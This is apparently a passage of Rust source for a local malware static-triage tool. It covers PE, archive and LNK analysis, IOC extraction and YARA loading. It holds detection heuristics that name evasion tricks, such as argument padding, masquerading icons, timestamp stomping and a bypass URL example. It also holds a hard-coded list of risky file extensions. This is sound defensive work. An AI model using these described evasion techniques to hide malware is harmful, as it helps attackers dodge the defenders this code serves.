//! Standalone local static-triage worker (`tools/crackortrap-static.exe`).
//! Performs offline PE analysis (goblin), archive inspection, LNK parsing,
//! Authenticode checks, IOC extraction, and VirusTotal YARA-X scanning,
//! loading all indicator rules dynamically from `rules/indicators.toml` and `rules/*.yar`.

#[path = "../file_compare.rs"]
mod file_compare;
#[path = "../rules_data.rs"]
mod rules_data;
#[path = "../static_types.rs"]
mod static_types;

use anyhow::{anyhow, Result};
use chrono::{DateTime, TimeZone, Utc};
use goblin::pe::{options::ParseOptions, PE};
use regex::bytes::Regex;
use rules_data::{load_indicators, IndicatorsConfig};
use serde_json::{json, Value};
use static_types::{
    build_hash_only_report, compute_basic_metrics, format_size, slice_entropy, ArchiveAnalysis,
    IocStrings, LnkAnalysis, LocalStaticReport, PeAnalysis, PeSectionInfo, StringRedFlag,
    YaraMatch, YaraScanReport,
};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fs::{self, File};
use std::io::{self, Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex, OnceLock};

/// Absolute path of a Windows system tool, so a same-named program elsewhere on PATH is never run.
fn system32(relative: &str) -> PathBuf {
    let windir = std::env::var_os("SystemRoot").unwrap_or_else(|| r"C:\Windows".into());
    PathBuf::from(windir).join("System32").join(relative)
}

fn check_authenticode_signature(filepath: &Path) -> Value {
    if !cfg!(windows) {
        return json!({"Status": "UnsupportedOS"});
    }

    let ps_script = concat!(
        "$sig = Get-AuthenticodeSignature -LiteralPath $env:VT_TARGET_FILE; ",
        "[PSCustomObject]@{",
        "Status = [string]$sig.Status; ",
        "StatusMessage = [string]$sig.StatusMessage; ",
        "SignerSubject = if ($sig.SignerCertificate) { [string]$sig.SignerCertificate.Subject } else { $null }; ",
        "SignerIssuer = if ($sig.SignerCertificate) { [string]$sig.SignerCertificate.Issuer } else { $null }; ",
        "TimeStamper = if ($sig.TimeStamperCertificate) { [string]$sig.TimeStamperCertificate.Subject } else { $null }; ",
        "IsOSBinary = [bool]$sig.IsOSBinary",
        "} | ConvertTo-Json -Compress"
    );

    let mut cmd = Command::new(system32(r"WindowsPowerShell\v1.0\powershell.exe"));
    cmd.args([
        "-NoProfile",
        "-NonInteractive",
        "-WindowStyle",
        "Hidden",
        "-Command",
        ps_script,
    ])
    .env("VT_TARGET_FILE", filepath.as_os_str())
    // A PSModulePath inherited from PowerShell 7 makes Windows PowerShell load incompatible modules
    // and Get-AuthenticodeSignature fail.
    .env_remove("PSModulePath");
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
    }
    let out = cmd.output();

    match out {
        Ok(o) if o.status.success() => {
            let txt = String::from_utf8_lossy(&o.stdout).trim().to_string();
            let mut sig: Value =
                serde_json::from_str(&txt).unwrap_or_else(|_| json!({"Status": "Unknown"}));
            // Windows answers "UnknownError" for formats that cannot carry a signature at all
            // (archives, shortcuts, text); that is not a signature problem.
            if sig["Status"] == "UnknownError" && sig["SignerSubject"].is_null() {
                sig["Status"] = json!("NotApplicable");
                sig["StatusMessage"] = json!("This file type does not carry an Authenticode signature.");
            }
            sig
        }
        Ok(_) => json!({"Status": "CheckFailed"}),
        Err(e) => json!({"Status": "CheckFailed", "Error": e.to_string()}),
    }
}

fn classify_suspicious_api<'a>(func: &str, ind: &'a IndicatorsConfig) -> Option<&'a str> {
    for (group, names) in &ind.pe.suspicious_apis {
        if names.iter().any(|n| n == func) {
            return Some(group.as_str());
        }
    }
    None
}

fn packer_hint_for_section<'a>(name_lower: &str, ind: &'a IndicatorsConfig) -> Option<&'a str> {
    ind.pe.packer_sections.get(name_lower).map(|s| s.as_str())
}

/// True when the debug directory carries an IMAGE_DEBUG_TYPE_REPRO entry (`/Brepro` builds, which
/// includes most Windows system files).
fn is_reproducible_build(pe: &PE, bytes: &[u8]) -> bool {
    const ENTRY_SIZE: usize = 28;
    const DEBUG_TYPE_REPRO: u32 = 16;
    let Some(table) = pe
        .header
        .optional_header
        .and_then(|opt| opt.data_directories.get_debug_table().copied())
    else {
        return false;
    };
    let Some(offset) = pe.sections.iter().find_map(|s| {
        let delta = table.virtual_address.checked_sub(s.virtual_address)?;
        (delta < s.size_of_raw_data)
            .then(|| s.pointer_to_raw_data as usize + delta as usize)
    }) else {
        return false;
    };
    (0..(table.size as usize / ENTRY_SIZE).min(32)).any(|i| {
        let at = offset + i * ENTRY_SIZE + 12;
        bytes
            .get(at..at + 4)
            .is_some_and(|b| b == DEBUG_TYPE_REPRO.to_le_bytes())
    })
}

fn analyze_pe(filepath: &Path, size_bytes: u64, ind: &IndicatorsConfig) -> Option<PeAnalysis> {
    if !(64..=250 * 1024 * 1024).contains(&size_bytes) {
        return None;
    }
    let mut f = File::open(filepath).ok()?;
    let mut mz = [0u8; 2];
    f.read_exact(&mut mz).ok()?;
    if &mz != b"MZ" {
        return None;
    }

    let bytes = fs::read(filepath).ok()?;
    // Packers often ship deliberately broken certificate or import tables: retry leniently so a
    // malformed table does not hide the whole executable from the analysis.
    let pe = [(true, true), (true, false), (false, false)]
        .into_iter()
        .find_map(|(resolve_rva, parse_attribute_certificates)| {
            PE::parse_with_opts(
                &bytes,
                &ParseOptions {
                    resolve_rva,
                    parse_attribute_certificates,
                },
            )
            .ok()
        })?;

    let machine = pe.header.coff_header.machine;
    let architecture = match machine {
        0x014C => "x86 (32-bit)".to_string(),
        0x8664 => "x64 (64-bit)".to_string(),
        0xAA64 => "ARM64".to_string(),
        other => format!("0x{other:X}"),
    };

    let (subsystem, is_dotnet, signature_table, has_tls) =
        if let Some(opt) = pe.header.optional_header {
            let sub = match opt.windows_fields.subsystem {
                1 => "Native/Driver".to_string(),
                2 => "Windows GUI".to_string(),
                3 => "Windows Console".to_string(),
                10 => "EFI".to_string(),
                other => other.to_string(),
            };
            let dd = opt.data_directories;
            let dotnet = dd.get_clr_runtime_header().is_some();
            // Unlike every other directory, this one holds a file offset instead of an RVA.
            let sig = dd
                .get_certificate_table()
                .filter(|c| c.size > 0)
                .map(|c| (c.virtual_address as u64, c.size as u64));
            let tls = dd.get_tls_table().map(|t| t.size > 0).unwrap_or(false);
            (sub, dotnet, sig, tls)
        } else {
            ("Unknown".to_string(), false, None, false)
        };

    let ts = pe.header.coff_header.time_date_stamp as i64;
    let compile_dt: DateTime<Utc> = Utc
        .timestamp_opt(ts, 0)
        .single()
        .unwrap_or_else(|| Utc.timestamp_opt(0, 0).unwrap());
    let now = Utc::now();
    let timestamp_anomaly = if is_reproducible_build(&pe, &bytes) {
        None // The field holds a content hash in reproducible builds, not a date.
    } else if ts == 0 {
        Some("Zeroed compile timestamp (reproducible build or packer)".to_string())
    } else if compile_dt > now + chrono::Duration::days(2) {
        Some(format!(
            "Future compile timestamp ({}) — likely stomped",
            compile_dt.format("%Y-%m-%d %H:%M:%S UTC")
        ))
    } else if compile_dt < Utc.with_ymd_and_hms(1995, 1, 1, 0, 0, 0).unwrap() {
        Some(format!(
            "Unusually old compile timestamp ({}) — reproducible build or stomped",
            compile_dt.format("%Y-%m-%d %H:%M:%S UTC")
        ))
    } else {
        None
    };

    let mut sections = Vec::new();
    let mut rwx_sections = Vec::new();
    let mut high_entropy_sections = Vec::new();
    let mut packer_hints_set = BTreeSet::new();
    let mut max_raw_end: u64 = 0;

    for sec in &pe.sections {
        let name = String::from_utf8_lossy(&sec.name)
            .trim_end_matches('\0')
            .to_string();
        let raw_start = sec.pointer_to_raw_data as usize;
        let raw_size = sec.size_of_raw_data as usize;
        let raw_end = raw_start.saturating_add(raw_size).min(bytes.len());
        if (raw_end as u64) > max_raw_end {
            max_raw_end = raw_end as u64;
        }

        let ent = if raw_start < raw_end {
            slice_entropy(&bytes[raw_start..raw_end])
        } else {
            0.0
        };

        let ch = sec.characteristics;
        let is_read = (ch & 0x4000_0000) != 0;
        let is_write = (ch & 0x8000_0000) != 0;
        let is_exec = (ch & 0x2000_0000) != 0;
        let perms = format!(
            "{}{}{}",
            if is_read { 'R' } else { '-' },
            if is_write { 'W' } else { '-' },
            if is_exec { 'X' } else { '-' }
        );

        if is_write && is_exec {
            rwx_sections.push(name.clone());
        }
        if ent >= 7.2 {
            high_entropy_sections.push(format!("{name} ({ent})"));
        }
        if let Some(hint) = packer_hint_for_section(&name.to_lowercase(), ind) {
            packer_hints_set.insert(hint.to_string());
        }

        sections.push(PeSectionInfo {
            name,
            virtual_size: sec.virtual_size,
            raw_size: sec.size_of_raw_data,
            entropy: ent,
            permissions: perms,
        });
    }

    let mut dlls = BTreeSet::new();
    let mut suspicious_api_imports: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for imp in &pe.imports {
        dlls.insert(imp.dll.to_string());
        if let Some(group) = classify_suspicious_api(&imp.name, ind) {
            let entry = suspicious_api_imports.entry(group.to_string()).or_default();
            let fname = imp.name.to_string();
            if !entry.contains(&fname) {
                entry.push(fname);
            }
        }
    }

    // The Authenticode signature sits after the last section but is not an appended payload.
    let signature_bytes = signature_table
        .filter(|(offset, _)| *offset >= max_raw_end && *offset < size_bytes)
        .map_or(0, |(offset, size)| size.min(size_bytes - offset));
    let overlay_size_bytes = if max_raw_end > 0 {
        size_bytes.saturating_sub(max_raw_end + signature_bytes)
    } else {
        0
    };
    let overlay_ratio_percent = if size_bytes > 0 {
        ((overlay_size_bytes as f64 / size_bytes as f64) * 10000.0).round() / 100.0
    } else {
        0.0
    };

    let packer_hints: Vec<String> = packer_hints_set.into_iter().collect();
    let likely_packed = !packer_hints.is_empty()
        || (!high_entropy_sections.is_empty() && pe.imports.len() < 25 && !is_dotnet)
        || (!rwx_sections.is_empty() && !high_entropy_sections.is_empty());

    Some(PeAnalysis {
        architecture,
        subsystem,
        is_dll: pe.is_lib,
        is_dotnet,
        compile_time_utc: compile_dt.format("%Y-%m-%d %H:%M:%S UTC").to_string(),
        timestamp_anomaly,
        has_embedded_signature_table: signature_table.is_some(),
        tls_callbacks_present: has_tls,
        total_imports: pe.imports.len(),
        imported_dll_count: dlls.len(),
        imported_dlls_sample: dlls.into_iter().take(200).collect(),
        suspicious_api_imports,
        sections,
        rwx_sections,
        high_entropy_sections,
        packer_hints,
        likely_packed,
        overlay_size_bytes,
        overlay_size_human: format_size(overlay_size_bytes),
        overlay_ratio_percent,
    })
}

const ARCHIVE_RISKY_EXTS: &[&str] = &[
    ".exe", ".dll", ".sys", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse",
    ".wsf", ".wsh", ".hta", ".msi", ".msp", ".com", ".pif", ".lnk", ".cpl", ".reg", ".jar",
    ".py", ".iso", ".img", ".vhd",
];

fn find_7z_binary() -> Option<PathBuf> {
    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            for p in [dir.join("7z.exe"), dir.join("tools").join("7z.exe")] {
                if p.is_file() {
                    return Some(p);
                }
            }
        }
    }
    for cand in [
        r"C:\Program Files\7-Zip\7z.exe",
        r"C:\Program Files (x86)\7-Zip\7z.exe",
    ] {
        let p = PathBuf::from(cand);
        if p.is_file() {
            return Some(p);
        }
    }
    if let Ok(path_env) = std::env::var("PATH") {
        for dir in std::env::split_paths(&path_env) {
            let p = dir.join("7z.exe");
            if p.is_file() {
                return Some(p);
            }
        }
    }
    None
}

fn analyze_archive(filepath: &Path, magic: &[u8], ext: &str) -> Option<ArchiveAnalysis> {
    if let Ok(f) = File::open(filepath) {
        if let Ok(mut archive) = zip::ZipArchive::new(f) {
            let total = archive.len();
            let mut encrypted = 0usize;
            let mut risky = Vec::new();
            let mut sample = Vec::new();

            for i in 0..total {
                if let Ok(entry) = archive.by_index_raw(i) {
                    // A name that cannot be decoded is still listed, so it cannot hide a file from the report.
                    let name = match entry.name() {
                        Ok(name) => name.into_owned(),
                        Err(_) => String::from_utf8_lossy(entry.name_raw()).into_owned(),
                    };
                    if entry.encrypted() {
                        encrypted += 1;
                    }
                    if sample.len() < 25 {
                        sample.push(name.clone());
                    }
                    let lower = name.to_lowercase();
                    if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                        risky.push(name);
                    }
                }
            }

            return Some(ArchiveAnalysis {
                format_note: format!(
                    "ZIP Archive ({}) — native Rust",
                    if ext.is_empty() { ".zip" } else { ext }
                ),
                total_entries: total,
                is_password_protected: encrypted > 0,
                encrypted_entry_count: encrypted,
                risky_nested_files: risky,
                sample_entries: sample,
            });
        }
    }

    let is_ext_archive = matches!(
        ext,
        ".7z" | ".rar" | ".iso" | ".img" | ".msi" | ".msp" | ".cab" | ".tar" | ".gz" | ".tgz" | ".xz" | ".bz2"
    ) || magic.starts_with(b"7z\xbc\xaf\x27\x1c")
        || magic.starts_with(b"Rar!\x1a\x07")
        || magic.starts_with(b"MSCF");

    if !is_ext_archive {
        return None;
    }

    if let Some(seven_z) = find_7z_binary() {
        let mut cmd = Command::new(&seven_z);
        cmd.args(["l", "-slt", "-p-"]).arg(filepath);
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000);
        }
        if let Ok(out) = cmd.output() {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let mut entries: Vec<String> = Vec::new();
            let mut encrypted = 0usize;
            let mut cur_path: Option<String> = None;
            let mut in_list = false;

            for line in stdout.lines() {
                let t = line.trim();
                if t == "----------" {
                    in_list = true;
                    continue;
                }
                if !in_list {
                    continue;
                }
                if let Some(p) = t.strip_prefix("Path = ") {
                    cur_path = Some(p.to_string());
                    entries.push(p.to_string());
                } else if t == "Encrypted = +" && cur_path.is_some() {
                    encrypted += 1;
                }
            }

            let header_encrypted = stderr.to_lowercase().contains("wrong password")
                || stdout.to_lowercase().contains("encrypted = +");

            if !entries.is_empty() || header_encrypted {
                let mut risky = Vec::new();
                let mut sample = Vec::new();
                for name in &entries {
                    if sample.len() < 25 {
                        sample.push(name.clone());
                    }
                    let lower = name.to_lowercase();
                    if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                        risky.push(name.clone());
                    }
                }
                return Some(ArchiveAnalysis {
                    format_note: format!("Archive/Installer ({ext}) — inspected via 7z.exe"),
                    total_entries: entries.len(),
                    is_password_protected: encrypted > 0 || header_encrypted,
                    encrypted_entry_count: encrypted.max(if header_encrypted { 1 } else { 0 }),
                    risky_nested_files: risky,
                    sample_entries: sample,
                });
            }
        }
    }

    if cfg!(windows) && !matches!(ext, ".msi" | ".msp") {
        let mut cmd = Command::new(system32("tar.exe"));
        cmd.arg("-tf").arg(filepath);
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000);
        }
        if let Ok(out) = cmd.output() {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let entries: Vec<String> = stdout
                .lines()
                .map(|l| l.trim().to_string())
                .filter(|l| !l.is_empty())
                .collect();
            let pass_err = stderr.to_lowercase().contains("passphrase")
                || stderr.to_lowercase().contains("encrypted")
                || stderr.to_lowercase().contains("password");

            if !entries.is_empty() || pass_err {
                let mut risky = Vec::new();
                let mut sample = Vec::new();
                for name in &entries {
                    if sample.len() < 25 {
                        sample.push(name.clone());
                    }
                    let lower = name.to_lowercase();
                    if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                        risky.push(name.clone());
                    }
                }
                return Some(ArchiveAnalysis {
                    format_note: format!("Archive ({ext}) — inspected via Windows tar.exe"),
                    total_entries: entries.len(),
                    is_password_protected: pass_err,
                    encrypted_entry_count: if pass_err { entries.len().max(1) } else { 0 },
                    risky_nested_files: risky,
                    sample_entries: sample,
                });
            }
        }
    }

    if matches!(ext, ".msi" | ".msp") {
        let bytes = fs::read(filepath).ok()?;
        let mut sample = Vec::new();
        let mut risky = Vec::new();
        let re = Regex::new(
            r"(?i)[A-Za-z0-9_\-.]{2,60}\.(?:exe|dll|ps1|bat|vbs|cmd|js|hta|scr|cab)",
        )
        .ok()?;
        let mut seen = BTreeSet::new();
        for m in re.find_iter(&bytes[..bytes.len().min(16 * 1024 * 1024)]) {
            let s = String::from_utf8_lossy(m.as_bytes()).to_string();
            if seen.insert(s.to_lowercase()) {
                if sample.len() < 25 {
                    sample.push(s.clone());
                }
                let lower = s.to_lowercase();
                if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                    risky.push(s);
                }
            }
        }
        return Some(ArchiveAnalysis {
            format_note: format!("Windows Installer ({ext}) — embedded payload references"),
            total_entries: seen.len(),
            is_password_protected: false,
            encrypted_entry_count: 0,
            risky_nested_files: risky,
            sample_entries: sample,
        });
    }

    None
}

/// Plain words such as `iex` must stand alone, otherwise `iexplore.exe` looks like a script trick.
fn contains_flag(text: &str, pattern: &str) -> bool {
    if !pattern.bytes().all(|b| b.is_ascii_alphanumeric()) {
        return text.contains(pattern);
    }
    text.split(|c: char| !c.is_ascii_alphanumeric()).any(|word| word == pattern)
}

fn analyze_lnk(
    filepath: &Path,
    magic: &[u8],
    ext: &str,
    ind: &IndicatorsConfig,
) -> Option<LnkAnalysis> {
    let is_lnk = magic.starts_with(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00])
        || ext == ".lnk";
    if !is_lnk {
        return None;
    }
    let data = fs::read(filepath).ok()?;
    if data.len() < 76 || u32::from_le_bytes([data[0], data[1], data[2], data[3]]) != 0x0000_004C {
        return None;
    }

    let flags = u32::from_le_bytes([data[20], data[21], data[22], data[23]]);
    let show_cmd_raw = u32::from_le_bytes([data[60], data[61], data[62], data[63]]);
    let show_command = match show_cmd_raw {
        0 => "SW_HIDE (Hidden Window!)".to_string(),
        1 => "SW_SHOWNORMAL".to_string(),
        2 => "SW_SHOWMINIMIZED (Minimized)".to_string(),
        3 => "SW_SHOWMAXIMIZED".to_string(),
        7 => "SW_SHOWMINNOACTIVE (Minimized/Stealth)".to_string(),
        other => format!("Unknown ({other})"),
    };

    let has_target_id_list = (flags & 0x01) != 0;
    let has_link_info = (flags & 0x02) != 0;
    let has_name = (flags & 0x04) != 0;
    let has_rel_path = (flags & 0x08) != 0;
    let has_work_dir = (flags & 0x10) != 0;
    let has_args = (flags & 0x20) != 0;
    let has_icon = (flags & 0x40) != 0;
    let is_unicode = (flags & 0x80) != 0;

    let mut pos = 76usize;
    if has_target_id_list && pos + 2 <= data.len() {
        let id_size = u16::from_le_bytes([data[pos], data[pos + 1]]) as usize;
        pos = pos.saturating_add(2).saturating_add(id_size).min(data.len());
    }

    let mut target_path: Option<String> = None;
    if has_link_info && pos + 4 <= data.len() {
        let info_size =
            u32::from_le_bytes([data[pos], data[pos + 1], data[pos + 2], data[pos + 3]]) as usize;
        let info_end = pos.saturating_add(info_size).min(data.len());
        if info_size >= 28 && pos + 20 <= info_end {
            let local_base_off = u32::from_le_bytes([
                data[pos + 16],
                data[pos + 17],
                data[pos + 18],
                data[pos + 19],
            ]) as usize;
            if local_base_off > 0 && pos + local_base_off < info_end {
                let slice = &data[pos + local_base_off..info_end];
                if let Some(nul) = slice.iter().position(|&b| b == 0) {
                    let s = String::from_utf8_lossy(&slice[..nul]).trim().to_string();
                    if !s.is_empty() {
                        target_path = Some(s);
                    }
                }
            }
        }
        pos = info_end;
    }

    let read_counted_str = |buf: &[u8], cursor: &mut usize| -> Option<String> {
        if *cursor + 2 > buf.len() {
            return None;
        }
        let char_count = u16::from_le_bytes([buf[*cursor], buf[*cursor + 1]]) as usize;
        *cursor += 2;
        if is_unicode {
            let byte_len = char_count.saturating_mul(2);
            if *cursor + byte_len > buf.len() {
                return None;
            }
            let u16s: Vec<u16> = buf[*cursor..*cursor + byte_len]
                .as_chunks::<2>()
                .0
                .iter()
                .map(|c| u16::from_le_bytes(*c))
                .collect();
            *cursor += byte_len;
            Some(String::from_utf16_lossy(&u16s))
        } else {
            if *cursor + char_count > buf.len() {
                return None;
            }
            let s = String::from_utf8_lossy(&buf[*cursor..*cursor + char_count]).to_string();
            *cursor += char_count;
            Some(s)
        }
    };

    if has_name {
        let _ = read_counted_str(&data, &mut pos);
    }
    let relative_path = if has_rel_path {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };
    let working_dir = if has_work_dir {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };
    let arguments = if has_args {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };
    let icon_location = if has_icon {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };

    if target_path.is_none() {
        let mut epos = pos;
        while epos + 8 <= data.len() {
            let blk_size =
                u32::from_le_bytes([data[epos], data[epos + 1], data[epos + 2], data[epos + 3]])
                    as usize;
            if blk_size < 8 || epos + blk_size > data.len() {
                break;
            }
            let sig = u32::from_le_bytes([
                data[epos + 4],
                data[epos + 5],
                data[epos + 6],
                data[epos + 7],
            ]);
            if sig == 0xA000_0001 && blk_size >= 268 {
                let ansi_slice = &data[epos + 8..epos + 268];
                if let Some(nul) = ansi_slice.iter().position(|&b| b == 0) {
                    let s = String::from_utf8_lossy(&ansi_slice[..nul]).trim().to_string();
                    if !s.is_empty() {
                        target_path = Some(s);
                    }
                }
            }
            epos += blk_size;
        }
    }

    let mut suspicious_indicators = Vec::new();
    let combined = format!(
        "{} {} {}",
        target_path.as_deref().unwrap_or(""),
        relative_path.as_deref().unwrap_or(""),
        arguments.as_deref().unwrap_or("")
    );
    let low = combined.to_lowercase();

    if matches!(show_cmd_raw, 0 | 2 | 7) {
        suspicious_indicators.push(format!("Stealth execution window mode: {show_command}"));
    }

    for entry in &ind.lnk.lolbins {
        if low.contains(entry.pattern.as_str()) {
            suspicious_indicators.push(entry.description.clone());
        }
    }

    for entry in &ind.lnk.flags {
        if contains_flag(&low, &entry.pattern)
            && !suspicious_indicators.iter().any(|s| s == &entry.description)
        {
            suspicious_indicators.push(entry.description.clone());
        }
    }

    if let Some(ref args) = arguments {
        let leading_spaces = args.chars().take_while(|c| c.is_whitespace()).count();
        if leading_spaces >= 25 {
            suspicious_indicators.push(format!(
                "Arguments padded with {leading_spaces} leading spaces (classic trick to hide payload off-screen in Windows Properties!)"
            ));
        }
    }

    if let Some(ref icon) = icon_location {
        let low_icon = icon.to_lowercase();
        let runs_script_host = ind
            .lnk
            .script_hosts
            .iter()
            .any(|h| low.contains(h.as_str()));
        let icon_looks_benign = ind
            .lnk
            .masquerade_icons
            .iter()
            .any(|i| low_icon.contains(i.as_str()));
        if runs_script_host && icon_looks_benign {
            suspicious_indicators.push(format!(
                "Icon masquerading: uses '{}' while launching a script/command host",
                icon
            ));
        }
    }

    Some(LnkAnalysis {
        target_path,
        relative_path,
        arguments: arguments.map(|a| a.trim().to_string()).filter(|a| !a.is_empty()),
        working_dir: working_dir.filter(|w| !w.trim().is_empty()),
        icon_location: icon_location.filter(|i| !i.trim().is_empty()),
        show_command,
        suspicious_indicators,
    })
}

fn is_public_ipv4(ip: &str) -> bool {
    let parts: Vec<u8> = ip.split('.').filter_map(|p| p.parse::<u8>().ok()).collect();
    if parts.len() != 4 {
        return false;
    }
    let (a, b, c, d) = (parts[0], parts[1], parts[2], parts[3]);
    if a == 0 || a == 10 || a == 127 || a >= 224 {
        return false;
    }
    if a == 169 && b == 254 {
        return false;
    }
    if a == 172 && (16..=31).contains(&b) {
        return false;
    }
    if a == 192 && b == 168 {
        return false;
    }
    if a == 100 && (64..=127).contains(&b) {
        return false;
    }
    if (b == 0 && c == 0) || (a <= 10 && d == 0) {
        return false;
    }
    true
}

/// Certificate, schema and licence hosts found in nearly every signed program.
const BENIGN_HOSTS: &[&str] = &[
    "schemas.microsoft.com",
    "crl.microsoft.com",
    "w3.org",
    "digicert.com",
    "verisign.com",
    "symcb.com",
    "symcd.com",
    "sectigo.com",
    "comodoca.com",
    "globalsign.com",
    "globalsign.net",
    "thawte.com",
    "entrust.net",
    "usertrust.com",
    "xmlsoap.org",
    "purl.org",
    "creativecommons.org",
    "gnu.org",
    "opensource.org",
    "openxmlformats.org",
    "ns.adobe.com",
];

/// Matches the URL's real host, so `https://evil.example/?x=digicert.com` is still reported.
fn is_benign_url(url: &str) -> bool {
    let low = url.to_lowercase();
    let rest = low.split_once("://").map_or(low.as_str(), |(_, rest)| rest);
    let (authority, path) = rest.split_at(rest.find(['/', '?', '#']).unwrap_or(rest.len()));
    let host = authority.rsplit('@').next().unwrap_or(authority);
    let host = host.split(':').next().unwrap_or(host);
    BENIGN_HOSTS
        .iter()
        .any(|b| host == *b || host.strip_suffix(b).is_some_and(|sub| sub.ends_with('.')))
        || (matches!(host, "microsoft.com" | "www.microsoft.com") && path.starts_with("/pki"))
}

const MAX_HITS_PER_PATTERN: usize = 6;

fn extract_ioc_strings(filepath: &Path, size_bytes: u64, ind: &IndicatorsConfig) -> IocStrings {
    const MAX_CHUNK: usize = 16 * 1024 * 1024;
    let mut chunks: Vec<Vec<u8>> = Vec::new();
    let mut truncated = false;

    if let Ok(mut f) = File::open(filepath) {
        if size_bytes <= (MAX_CHUNK as u64) * 2 {
            let mut buf = Vec::with_capacity(size_bytes as usize);
            let _ = f.read_to_end(&mut buf);
            chunks.push(buf);
        } else {
            truncated = true;
            for offset in [0, size_bytes - MAX_CHUNK as u64] {
                let mut part = Vec::with_capacity(MAX_CHUNK);
                if f.seek(SeekFrom::Start(offset)).is_ok()
                    && (&mut f).take(MAX_CHUNK as u64).read_to_end(&mut part).is_ok()
                {
                    chunks.push(part);
                }
            }
        }
    }

    let url_re = Regex::new(r"https?://[A-Za-z0-9\-._~:/?#\[\]@!$&'()*+,;=%]{5,200}").unwrap();
    let ip_re = Regex::new(
        r"(?:^|[^0-9.])((?:(?:25[0-5]|2[0-4][0-9]|1[0-9]{2}|[1-9]?[0-9])\.){3}(?:25[0-5]|2[0-4][0-9]|1[0-9]{2}|[1-9]?[0-9]))(?:[^0-9.]|$)",
    )
    .unwrap();

    let patterns: Vec<(&str, &str, Regex)> = ind
        .ioc
        .suspicious_patterns
        .iter()
        .filter_map(|p| {
            Regex::new(&p.regex)
                .ok()
                .map(|re| (p.name.as_str(), p.severity.as_str(), re))
        })
        .collect();

    let mut urls = BTreeSet::new();
    let mut ips = BTreeSet::new();
    let mut hits = Vec::new();
    let mut seen_hits = BTreeSet::new();
    let mut hits_per_pattern = vec![0usize; patterns.len()];

    for chunk in &chunks {
        let mut wide = Vec::with_capacity(chunk.len() / 2);
        let mut i = 0;
        while i + 1 < chunk.len() {
            if (0x20..=0x7E).contains(&chunk[i]) && chunk[i + 1] == 0 {
                wide.push(chunk[i]);
                i += 2;
            } else {
                wide.push(b' ');
                i += 1;
            }
        }

        for buf in [chunk.as_slice(), wide.as_slice()] {
            for m in url_re.find_iter(buf) {
                if urls.len() >= 60 {
                    break;
                }
                let u = String::from_utf8_lossy(m.as_bytes())
                    .trim_end_matches(&['.', ',', ')', ';', ':', '"', '\''][..])
                    .to_string();
                if !is_benign_url(&u) {
                    urls.insert(u);
                }
            }

            for cap in ip_re.captures_iter(buf) {
                if ips.len() >= 40 {
                    break;
                }
                if let Some(m) = cap.get(1) {
                    let ip = String::from_utf8_lossy(m.as_bytes()).to_string();
                    if is_public_ipv4(&ip) {
                        ips.insert(ip);
                    }
                }
            }

            for (idx, (name, sev, re)) in patterns.iter().enumerate() {
                for m in re.find_iter(buf) {
                    // Cap each indicator separately so one noisy pattern cannot crowd out the rest.
                    if hits_per_pattern[idx] >= MAX_HITS_PER_PATTERN || hits.len() >= 60 {
                        break;
                    }
                    let ev: String = String::from_utf8_lossy(m.as_bytes())
                        .trim()
                        .chars()
                        .take(160)
                        .collect();
                    let key = ((*name).to_string(), ev.to_lowercase());
                    if seen_hits.insert(key) {
                        hits_per_pattern[idx] += 1;
                        hits.push(StringRedFlag {
                            indicator: (*name).to_string(),
                            severity: (*sev).to_string(),
                            evidence: ev,
                        });
                    }
                }
            }
        }
    }

    IocStrings {
        scanned_partially: truncated,
        external_urls: urls.into_iter().take(150).collect(),
        external_ips: ips.into_iter().take(100).collect(),
        suspicious_string_hits: hits,
    }
}

struct CachedYaraRules {
    fingerprint: String,
    rules: yara_x::Rules,
    rule_files: Vec<String>,
    loaded_rule_count: usize,
    errors: Vec<String>,
}

static YARA_RULES_CACHE: OnceLock<Mutex<HashMap<PathBuf, Arc<CachedYaraRules>>>> = OnceLock::new();

fn split_yara_source(src: &str) -> (String, Vec<String>) {
    let mut imports = Vec::new();
    let mut blocks: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut in_rule = false;

    for line in src.lines() {
        let trimmed = line.trim_start();
        if !in_rule && trimmed.starts_with("import ") {
            imports.push(line.to_string());
            continue;
        }
        let starts_rule = trimmed.starts_with("rule ")
            || trimmed.starts_with("private rule ")
            || trimmed.starts_with("global rule ")
            || trimmed.starts_with("global private rule ")
            || trimmed.starts_with("private global rule ");
        if starts_rule && !trimmed.starts_with("//") && !trimmed.starts_with('*') {
            if in_rule && !current.trim().is_empty() {
                blocks.push(std::mem::take(&mut current));
            }
            in_rule = true;
            current.push_str(line);
            current.push('\n');
        } else if in_rule {
            current.push_str(line);
            current.push('\n');
        }
    }
    if in_rule && !current.trim().is_empty() {
        blocks.push(current);
    }
    (imports.join("\n"), blocks)
}

fn compile_yara_file_resilient(
    compiler: &mut yara_x::Compiler,
    fname: &str,
    src: &str,
    errors: &mut Vec<String>,
) -> usize {
    let (imports, blocks) = split_yara_source(src);
    let total_blocks = blocks.len().max(1);

    let mut test_c = yara_x::Compiler::new();
    test_c.relaxed_re_syntax(true);
    if test_c.add_source(src).is_ok() && compiler.add_source(src).is_ok() {
        return total_blocks;
    }

    let mut loaded = 0usize;
